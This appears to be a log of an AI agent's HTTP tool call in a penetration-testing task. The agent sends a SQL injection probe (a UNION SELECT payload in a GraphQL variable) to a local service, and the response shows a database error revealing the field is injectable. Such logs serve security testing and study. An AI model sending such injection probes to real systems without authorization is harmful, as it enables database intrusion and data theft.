# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-2
- **Call ID**: 3KfMER7w45FjJyDbHtyvuYBbP2L

## Parameters

Parameter generation took **3.08s**

### Raw AI Response

``````````
{"@action":"call-tool","tool":"do_http_request","params":{"url":"http://127.0.0.1:32823/graphql/","method":"POST","content-type":"application/json","redirect-times":0,"show-request":"yes","timeout":15}}

<|TOOL_PARAM_body_TdK78|>
{"query":"query($t: String!) { jobs(jobType: $t) { __typename } }","variables":{"t":"1' UNION SELECT NULL, NULL--"}}
<|TOOL_PARAM_body_END_TdK78|>
``````````

### Parsed Parameters (YAML)

``````````yaml
body: '{"query":"query($t: String!) { jobs(jobType: $t) { __typename } }","variables":{"t":"1'' UNION SELECT NULL, NULL--"}}'
content-type: application/json
https: auto
method: POST
redirect-times: 0
show-request: "yes"
timeout: 15
url: http://127.0.0.1:32823/graphql/
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: URL (POST http://127.0.0.1:32823/graphql/)
[info] request packet (348 bytes):
POST /graphql/ HTTP/1.1
Host: 127.0.0.1:32823
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Content-Type: application/json
Content-Length: 116

{"query":"query($t: String!) { jobs(jobType: $t) { __typename } }","variables":{"t":"1' UNION SELECT NULL, NULL--"}}
[info] remote 127.0.0.1:32823 is open
[info] dns: 201ns, connect: 184.315µs, server: 4.678656ms, total: 5.111326ms
[info] response: HTTP/1.1 200 OK (body size: 187)
[info] request packet [size:348] saved to /home/djx/yakit-projects/temp/http-request-2808417220.txt
[info] response packet [size:313] saved to /home/djx/yakit-projects/temp/http-response-2970744176.txt
[info] response packet (313 bytes):
HTTP/1.1 200 OK
date: Wed, 09 Dec 2026 02:14:22 GMT
server: uvicorn
content-type: application/json
Content-Length: 187

{"data": null, "errors": [{"message": "SELECTs to the left and right of UNION do not have the same number of result columns", "locations": [{"line": 1, "column": 22}], "path": ["jobs"]}]}
``````````

## STDERR

(empty)
